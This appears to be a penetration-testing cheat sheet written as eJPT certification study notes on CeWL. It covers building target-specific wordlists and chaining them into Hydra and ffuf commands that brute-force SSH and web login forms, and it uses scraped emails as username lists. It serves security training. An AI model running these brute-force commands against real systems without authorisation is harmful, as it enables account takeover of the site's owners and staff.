# CeWL - Custom Wordlist Generator

## What is CeWL?

CeWL (Custom Word List Generator) is a tool that spiders a target website and generates a wordlist from the words it finds on the pages. The idea is that people often use passwords related to their organisation, product names, or content on their own website — so a wordlist built from the target's own content is often more effective than a generic one like rockyou.txt.

**When to use it:** Before running Hydra or ffuf against a login page. Use CeWL to generate a target-specific wordlist, then feed it into your brute force tool. Particularly effective against company intranets, CMS platforms (WordPress, Joomla), and any site where staff likely chose passwords related to company content.

---

## Basic Syntax

```
cewl [options] <url>
```

---

## Common Examples

```bash
# Basic — spider the site and output wordlist to terminal
cewl http://<target>

# Save wordlist to a file (almost always do this)
cewl http://<target> -w wordlist.txt

# Set spider depth (default is 2 — how many links deep to follow)
cewl http://<target> -d 3 -w wordlist.txt

# Set minimum word length (default is 3 — increase to reduce noise)
cewl http://<target> -m 5 -w wordlist.txt

# Include numbers in the wordlist (default: excluded)
cewl http://<target> --with-numbers -w wordlist.txt

# Combine depth + min length + numbers (recommended)
cewl http://<target> -d 3 -m 5 --with-numbers -w wordlist.txt

# Also extract email addresses found on the site (useful for username lists)
cewl http://<target> -e -w wordlist.txt

# Authenticated crawl — pass a cookie for pages behind login
cewl http://<target> -H "Cookie: session=<value>" -w wordlist.txt

# Basic Auth
cewl http://<target> --auth_type basic --auth_user admin --auth_pass password -w wordlist.txt

# Verbose — see what pages are being spidered
cewl http://<target> -v -w wordlist.txt

# Follow redirects
cewl http://<target> --follow-redirect -w wordlist.txt
```

---

## Flag Reference

|Flag|Description|
|---|---|
|`-w <file>`|Save output to file|
|`-d <depth>`|Spider depth (default: 2)|
|`-m <length>`|Minimum word length (default: 3)|
|`--with-numbers`|Include words containing numbers|
|`-e`|Extract email addresses|
|`-H <header>`|Add custom HTTP header (repeatable)|
|`--auth_type`|Auth type: `basic` or `digest`|
|`--auth_user`|Username for authenticated crawl|
|`--auth_pass`|Password for authenticated crawl|
|`--follow-redirect`|Follow HTTP redirects|
|`-v`|Verbose — show URLs being spidered|
|`--lowercase`|Convert all words to lowercase|
|`--ua <string>`|Set custom User-Agent|
|`-o`|Include words from offsite links|

---

## Combining CeWL with Hydra

The most common eJPT use case — generate a site-specific wordlist, then brute force the login:

```bash
# Step 1 — generate wordlist from target
cewl http://<target> -d 3 -m 5 --with-numbers -w cewl_wordlist.txt

# Step 2 — brute force SSH with the custom wordlist
hydra -l admin -P cewl_wordlist.txt ssh://<target>

# Step 3 — brute force a web login form
hydra -l admin -P cewl_wordlist.txt <target> http-post-form \
  "/login:username=^USER^&password=^PASS^:F=Invalid credentials"
```

## Combining CeWL with ffuf

```bash
# Generate wordlist
cewl http://<target> -d 2 -m 6 -w cewl_wordlist.txt

# Use it for login brute force with ffuf
ffuf -w cewl_wordlist.txt:W2 -w users.txt:W1 \
  -X POST \
  -d "username=W1&password=W2" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -u http://<target>/login \
  -fc 200
```

---

## eJPT Tips

- **Always save to a file** — terminal output is hard to pipe cleanly into other tools.
- **Increase `-m` to 6 or 7** — shorter words are often common English words that aren't useful as passwords. Longer words from the site are far more likely to be company/product-specific passwords.
- **`--with-numbers` matters** — version numbers, years, and product codes on a site (e.g. `Product2024`, `v3.1`) are exactly what people use as passwords.
- **Use `-e` for usernames** — emails scraped from the site give you a ready username list to feed into Hydra or ffuf alongside the password wordlist.
- **Combine with rockyou.txt** — if CeWL doesn't crack it, fall back to rockyou. CeWL first because it's fast and targeted; rockyou as a fallback because it's comprehensive.
- **Authenticated pages have richer content** — if you have any credentials (even low-privilege), crawl the authenticated pages with `-H "Cookie: ..."` for a better wordlist.